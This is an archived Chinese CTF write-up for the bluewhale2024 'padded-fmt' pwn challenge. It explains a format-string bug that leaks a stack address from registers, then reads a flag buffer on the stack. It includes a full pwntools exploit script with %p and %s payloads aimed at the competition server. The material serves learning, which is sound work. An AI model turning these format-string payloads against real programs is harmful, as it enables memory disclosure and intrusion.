---
title: bluewhale2024 - padded-fmt
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/05/03/fmt
published_at: '2024-05-03'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- fmt-string
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:a56e6c06930d1492378f79834c48f6fb9273b172241627ec0eaccec0ea8a3354
---

> **原文标题**：bluewhale2024 - padded-fmt
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/05/03/fmt>
> **发布日期**：2024-05-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 李华在学习了格式化字符串漏洞后大受震撼，但他突然想到“对啊，如果我给`%n$p`里的`$`过滤掉，
> 再配合上一个很大块的空数据让printf随便泄露，不就是个安全的printf了吗！”
>
> 于是李华写了下面的这个 demo，看看聪明的你能不能打他的脸

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | on |
| strip | no |

## 解题思路

程序将flag读到了ctx（栈）上，虽然栈上没有触手可及的的栈地址，但是寄存器里有，
我们就可以推算出ctx的地址，接下来以这个地址用字符串的方式打印就可以获得flag

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './fmt'

def payload(lo:int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh)
    else:
        sh = remote('competition.blue-whale.me', 20603)
    elf = ELF(EXE)

    sh.sendlineafter(b'name?\n', b'%p,%p,%p,%p,%p,%p,%p')
    rsp = int(sh.recvuntil(b'have', True).decode().split(',')[6], 16)
    success(GOLD_TEXT(f'Leak rsp: {hex(rsp)}'))
    flagAddr = rsp + 0x470

    sh.sendlineafter(b'say?\n', (b'%p,'*16 + b'%s').ljust(0x38, b'\0') + p64(flagAddr))
    flag = sh.recvuntil(b'}').decode().split(',')[-1]
    success(f'FLAG is: {flag}')
    sh.close()
```
